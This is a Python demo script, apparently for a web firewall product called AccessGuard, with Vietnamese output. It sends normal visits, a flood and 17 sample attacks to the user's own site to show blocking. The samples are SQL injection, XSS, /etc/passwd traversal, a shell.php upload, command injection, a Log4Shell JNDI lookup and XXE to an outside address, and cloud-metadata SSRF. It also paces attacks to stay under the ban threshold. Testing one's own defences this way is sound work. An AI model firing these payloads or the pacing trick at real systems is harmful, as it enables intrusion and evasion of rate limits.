"""Send ordinary visits and harmless attack samples to your own protected website.

    python evaluation/visit.py shop.example.com

Every request really goes through the gateway, so it shows up on the dashboard.
Only run this against a website you own. Samples are the ones in gateway/shield_test.go
and do nothing on a website that ignores them.
"""

import argparse, http.client, json, random, ssl, tempfile, threading, time
from concurrent.futures import ThreadPoolExecutor
from collections import Counter
from pathlib import Path
from urllib.parse import quote

BROWSER = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/140.0 Safari/537.36"  # fmt: skip
FORM, JS = "application/x-www-form-urlencoded", "application/json"
FILE = '--b\r\nContent-Disposition: form-data; name="file"; filename="shell.php"\r\n\r\nx\r\n--b--\r\n'  # fmt: skip


def q(text):
    return "/s?q=" + quote(text)


# name, method, path, content type, body, user agent
ATTACKS = [
    ("Chèn lệnh lấy trộm dữ liệu", "GET", q("1' UNION SELECT 1,2--"), "", "", ""),
    ("Cài mã độc vào trang", "GET", q("<script>alert(1)</script>"), "", "", ""),
    ("Mò tệp bí mật của máy chủ", "GET", "/a?f=..%2f..%2fetc/passwd", "", "", ""),
    ("Tải tệp độc lên", "POST", "/up", "multipart/form-data; boundary=b", FILE, ""),
    ("Bắt máy chủ chạy lệnh", "GET", q("127.0.0.1; cat /etc/passwd"), "", "", ""),
    ("Tìm tệp cấu hình bị lộ", "GET", "/.env", "", "", ""),
    ("Công cụ quét tự động", "GET", "/", "", "", "sqlmap/1.8#stable"),
    ("Chạy mã PHP", "POST", "/c", FORM, "q=" + quote("eval($_POST[1]);"), ""),
    ("Chạy mã Java (Log4Shell)", "GET", "/", "", "", "${jndi:ldap://203.0.113.1/a}"),
    ("Chạy mã ASP", "POST", "/c", FORM, "q=" + quote("<% eval request(1) %>"), ""),
    ("Gửi dữ liệu đóng gói độc hại", "POST", "/c", FORM, "q=rO0ABXNyABFqYXZh", ""),
    ("Nhúng tệp lạ vào trang", "GET", "/?page=file:///etc/passwd", "", "", ""),
    ("Chèn vào mẫu giao diện", "GET", q("{{7*7}}"), "", "", ""),
    ("Đăng nhập không cần mật khẩu", "POST", "/login", JS, '{"user":"admin","password":{"$gt":""}}', ""),
    ("Đọc trộm tệp qua XML", "POST", "/c", "application/xml", '<!DOCTYPE a [<!ENTITY x SYSTEM "http://203.0.113.1/">]><a>&x;</a>', ""),
    ("Mượn máy chủ vào mạng nội bộ", "GET", "/?url=http://169.254.169.254/latest/meta-data", "", "", ""),
    ("Chèn dòng vào phản hồi", "GET", "/?next=%0d%0aSet-Cookie:%20a=1", "", "", ""),
]  # fmt: skip
PAGE_MARK = "Máy chủ demo"  # in the real demo page, missing from a challenge page
QUICK = 7  # the gateway blocks an address after 10 attacks in 60 seconds
VISITS = ["/", "/?trang=gioi-thieu", "/?q=giay+the+thao", "/?trang=lien-he", "/?q=ao+khoac&trang=2"]  # fmt: skip
GREEN, RED, BOLD, DIM, END = "\033[32m", "\033[31m", "\033[1m", "\033[2m", "\033[0m"


class Site:
    def __init__(self, host):
        # The python.org build on macOS ships without root certificates.
        system = Path("/etc/ssl/cert.pem")
        self.context = ssl.create_default_context(cafile=system if system.exists() else None)  # fmt: skip
        self.host, self.count = host, Counter()
        self.past = Path(tempfile.gettempdir()) / "accessguard-visit.json"

    def send(self, method, path, kind="", body="", agent=""):
        """Returns "ok", "attack" (recognised), "banned" (address blocked) or a status."""
        headers = {"User-Agent": agent or BROWSER, "Accept": "text/html"}
        if kind:
            headers["Content-Type"] = kind
        link = http.client.HTTPSConnection(self.host, timeout=10, context=self.context)
        try:
            link.request(method, path, body.encode() or None, headers)
            reply = link.getresponse()
            text = reply.read(20000).decode("utf-8", "replace")
        finally:
            link.close()
        if reply.status == 403:
            if "tạm chặn" in text:
                result = "banned"
            elif "BalooProxy" in text or "ratelimit" in text.lower():
                result = "flood"  # rate-limited for sending too fast
            else:
                result = "attack"
        elif reply.status == 200 and PAGE_MARK not in text:
            result = "challenge"  # browser-check page
        else:
            result = "ok" if reply.status < 400 else str(reply.status)
        self.count[result] += 1
        return result

    def visit(self):
        return self.send("GET", random.choice(VISITS))

    def attack(self, sample):
        return self.send(*sample[1:])

    def recent(self):
        try:
            times = json.loads(self.past.read_text())
        except (OSError, ValueError):
            times = []
        return [t for t in times if time.time() - t < 65]

    def pace(self, gap):
        """Visit like an ordinary customer until another attack is safe to send."""
        until = time.time() + gap
        while time.time() < until or len(self.recent()) >= QUICK:
            if self.visit() == "banned":
                return False
            time.sleep(random.uniform(0.4, 1.2))
        self.past.write_text(json.dumps(self.recent() + [time.time()]))
        return True


def flood(site, total=400, workers=12):
    print(f"\nGửi dồn dập {total} yêu cầu thường từ một máy...")
    print("Nhìn ô \"Yêu cầu mỗi giây\" trên trang quản trị.\n")
    start, done, challenged, lock = time.time(), [0], [0], threading.Lock()

    def one(_):
        try:
            result = site.send("GET", "/?trang=" + str(random.randrange(99999)))
        except (OSError, http.client.HTTPException):
            result = "lỗi"
        with lock:
            done[0] += 1
            n = done[0]
            if result in ("challenge", "flood", "banned") or result.isdigit():
                challenged[0] += 1
            rate = n / max(0.1, time.time() - start)
            if n % 20 == 0 or (challenged[0] == 1 and result != "ok"):
                tail = f"   {RED}gateway bắt xác minh trình duyệt{END}" if challenged[0] else ""
                print(f"\r  Đã gửi {n:>3}, khoảng {rate:.0f} yêu cầu/giây{tail}", end="", flush=True)

    with ThreadPoolExecutor(workers) as pool:
        list(pool.map(one, range(total)))
    took, served = time.time() - start, done[0] - challenged[0]
    print(f"\n\n  {BOLD}Gửi {total} yêu cầu trong {took:.0f} giây (~{total / max(0.1, took):.0f} mỗi giây).{END}")
    if served > 20:
        print(f"  Khoảng {served} lượt đầu lọt qua, rồi gateway bắt máy này xác minh trình duyệt.")
    elif challenged[0]:
        print("  Máy này còn trong diện xác minh từ lần chạy trước nên bị giữ ngay.")
    print(f"  {DIM}Trình duyệt thật tự qua được, công cụ này thì không. Vài phút sau tự hết.{END}")
    print("  Mục HTTP Flood trên trang quản trị giờ có địa chỉ này.\n")


def blocked():
    print(f"\n  {RED}{BOLD}Máy này đang bị chặn 30 phút.{END}")
    print("  Gỡ: trang quản trị > HTTP Flood > Gỡ chặn, rồi chạy lại.\n")


def customers(site, n=60):
    print(f"\nGửi {n} lượt khách xem trang bình thường...\n")
    for i in range(n):
        if site.visit() == "banned":
            return blocked()
        print(f"\r  {i + 1}/{n} lượt, trang mở được: {site.count['ok']}", end="", flush=True)  # fmt: skip
        time.sleep(random.uniform(0.1, 0.4))
    print()


def attacks(site, samples, gap):
    print("\nVừa có khách bình thường, vừa có kẻ tấn công...\n")
    stopped = 0
    for i, sample in enumerate(samples, 1):
        if not site.pace(gap):
            return blocked()
        result = site.attack(sample)
        if result == "banned":
            return blocked()
        stopped += result == "attack"
        mark = f"{GREEN}ĐÃ CHẶN{END}" if result == "attack" else f"{RED}LỌT ({result}){END}"  # fmt: skip
        print(f"  {i:>2}. {sample[0]:32}{mark}   {DIM}khách vẫn vào: {site.count['ok']} lượt{END}", flush=True)  # fmt: skip
    print(f"\n  {BOLD}Chặn {stopped}/{len(samples)} lần tấn công, {site.count['ok']} lượt khách vào bình thường.{END}\n")  # fmt: skip


def burst(site, n=120):
    print("\nTấn công dồn dập từ một máy...\n")
    first = None
    for i in range(1, n + 1):
        result = site.attack(random.choice(ATTACKS))
        if result == "banned" and first is None:
            first = i
            print(f"  {RED}Sau {i - 1} lần tấn công, cả máy bị chặn.{END} Vẫn tiếp tục gửi...", flush=True)  # fmt: skip
        elif first is None:
            print(f"  Lần {i}: {GREEN}ĐÃ CHẶN{END}", flush=True)
        time.sleep(0.05)
    print(f"\n  Đã gửi {n} lần, lọt qua: {n - site.count['attack'] - site.count['banned']}")
    if site.visit() == "banned":
        blocked()


def main():
    p = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    p.add_argument("host", help="A website you own, protected by AccessGuard")
    p.add_argument("--mode", choices=["1", "2", "3", "4", "5"])
    a = p.parse_args()
    if not a.mode:
        print(f"\n{BOLD}GỬI TRUY CẬP THẬT VÀO {a.host}{END}")
        print("Mở trang quản trị, mục Thống kê, để xem số nhảy theo.\n")
        print("  1. Khách bình thường: 60 lượt, khoảng 30 giây")
        print("  2. Tấn công nhanh:    7 kiểu, khoảng 25 giây")
        print("  3. Tấn công đủ:       17 kiểu, khoảng 2 phút rưỡi")
        print("  4. Tấn công dồn dập:  máy này sẽ bị chặn 30 phút")
        print("  5. Gửi dồn dập (flood): 400 yêu cầu, bật xác minh trình duyệt\n")
        a.mode = input("Chọn 1, 2, 3, 4 hoặc 5 rồi nhấn Enter: ").strip()
    site = Site(a.host)
    try:
        if a.mode == "1":
            customers(site)
        elif a.mode == "2":
            attacks(site, ATTACKS[:QUICK], 2)
        elif a.mode == "3":
            attacks(site, ATTACKS, 8)
        elif a.mode == "4":
            burst(site)
        elif a.mode == "5":
            flood(site)
        else:
            print("Chưa chọn đúng số.")
    except (OSError, http.client.HTTPException) as e:
        print(f"\nKhông kết nối được: {e}")


if __name__ == "__main__":
    main()
